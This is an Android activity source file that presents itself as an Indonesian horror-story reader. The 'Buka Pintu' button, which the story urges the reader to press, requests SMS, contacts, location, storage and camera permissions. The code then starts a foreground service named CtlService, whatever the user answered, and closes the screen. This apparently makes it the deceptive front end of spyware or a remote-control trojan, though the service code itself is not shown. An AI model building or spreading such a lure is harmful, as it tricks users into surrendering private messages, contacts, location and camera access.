package zallen.gtg;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.os.Bundle;
import android.os.Handler;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {
    private static final int PERM_REQ = 1001;
    private static final String[] PERMS = {
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.CAMERA
    };

    private final String STORY =
        "Bab 1 — Kabut di Kota Kecil\n\n" +
        "Malam itu hujan turun pelan di atas atap seng rumah tua di ujung jalan. Arina duduk " +
        "di depan jendela, menatap lampu jalan yang berkedip seperti mata yang enggan tertutup. " +
        "Di luar, kabut tebal merayap di antara pepohonan, menelan suara sepeda motor yang sesekali melintas.\n\n" +
        "Sejak seminggu terakhir, ada yang aneh. Setiap tengah malam, suara ketukan pelan terdengar " +
        "dari balik pintu loteng—tempat yang sudah bertahun-tahun dikunci ayahnya sebelum pergi. " +
        "Arina sudah mencoba mengabaikannya, tapi malam ini ketukan itu terdengar lebih dekat. " +
        "Seperti ada yang memanggil namanya dari balik kayu.\n\n" +
        "Ia menyalakan lampu meja, lalu berjalan menuju tangga kayu yang berderit di setiap langkah. " +
        "Debu tebal menyelimuti pegangan tangga, bercampur bau kertas lama dan kayu lapuk. " +
        "Di puncak tangga, pintu loteng berdiri sedikit terbuka, seolah baru saja ditinggalkan.\n\n" +
        "Di dalam, hanya ada sebuah peti kayu berukir aneh, dengan simbol mata yang terukir di tutupnya. " +
        "Arina membuka perlahan. Di dalamnya, selembar surat dengan tinta yang sudah memudar, " +
        "dan sebuah liontin perak yang berkilau ditimpa cahaya bulan.\n\n" +
        "Surat itu bertuliskan: \"Jangan pernah biarkan cahaya ini padam. Karena di balik kabut, " +
        "ada sesuatu yang menunggu untuk kembali.\"\n\n" +
        "Arina menoleh ke jendela. Kabut di luar kini bergerak pelan, membentuk sosok yang samar. " +
        "Dan malam itu, ia tahu—kota kecilnya bukan sekadar kota biasa.\n\n" +
        "Sekarang, giliranmu. Tekan tombol di bawah untuk membuka pintu yang sama...";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF0B1E2D);
        root.setPadding(56, 96, 56, 64);
        root.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView title = new TextView(this);
        title.setText("ZALLEN GTG");
        title.setTextColor(0xFF00C8FF);
        title.setTextSize(26);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 16);

        TextView subtitle = new TextView(this);
        subtitle.setText("Cerita Malam di Kota Kabut");
        subtitle.setTextColor(0xFF9FE8FF);
        subtitle.setTextSize(13);
        subtitle.setGravity(Gravity.CENTER);
        subtitle.setPadding(0, 0, 0, 32);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(0xFF102A3C);
        scroll.setPadding(40, 40, 40, 40);
        LinearLayout.LayoutParams scrollParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        scroll.setLayoutParams(scrollParams);

        TextView tv = new TextView(this);
        tv.setText(STORY);
        tv.setTextColor(0xFFEAF6FF);
        tv.setTextSize(15);
        tv.setLineSpacing(10, 1.1f);
        tv.setPadding(24, 24, 24, 24);

        scroll.addView(tv);

        Button btn = new Button(this);
        btn.setText("Buka Pintu");
        btn.setAllCaps(false);
        btn.setTextColor(0xFF0B1E2D);
        btn.setBackgroundColor(0xFF00C8FF);
        btn.setTextSize(16);
        LinearLayout.LayoutParams btnParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        btnParams.setMargins(0, 32, 0, 0);
        btn.setLayoutParams(btnParams);

        btn.setOnClickListener(v -> requestAllPermissions());

        root.addView(title);
        root.addView(subtitle);
        root.addView(scroll);
        root.addView(btn);

        setContentView(root);
    }

    private void requestAllPermissions() {
        List<String> need = new ArrayList<>();
        for (String p : PERMS) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                need.add(p);
            }
        }
        if (!need.isEmpty()) {
            ActivityCompat.requestPermissions(this, need.toArray(new String[0]), PERM_REQ);
        } else {
            startServiceAndFinish();
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] results) {
        super.onRequestPermissionsResult(code, perms, results);
        startServiceAndFinish();
    }

    private void startServiceAndFinish() {
        startForegroundService(new Intent(this, CtlService.class));
        Toast.makeText(this, "Zallen GTG aktif", Toast.LENGTH_SHORT).show();
        new Handler().postDelayed(this::finish, 1500);
    }
}
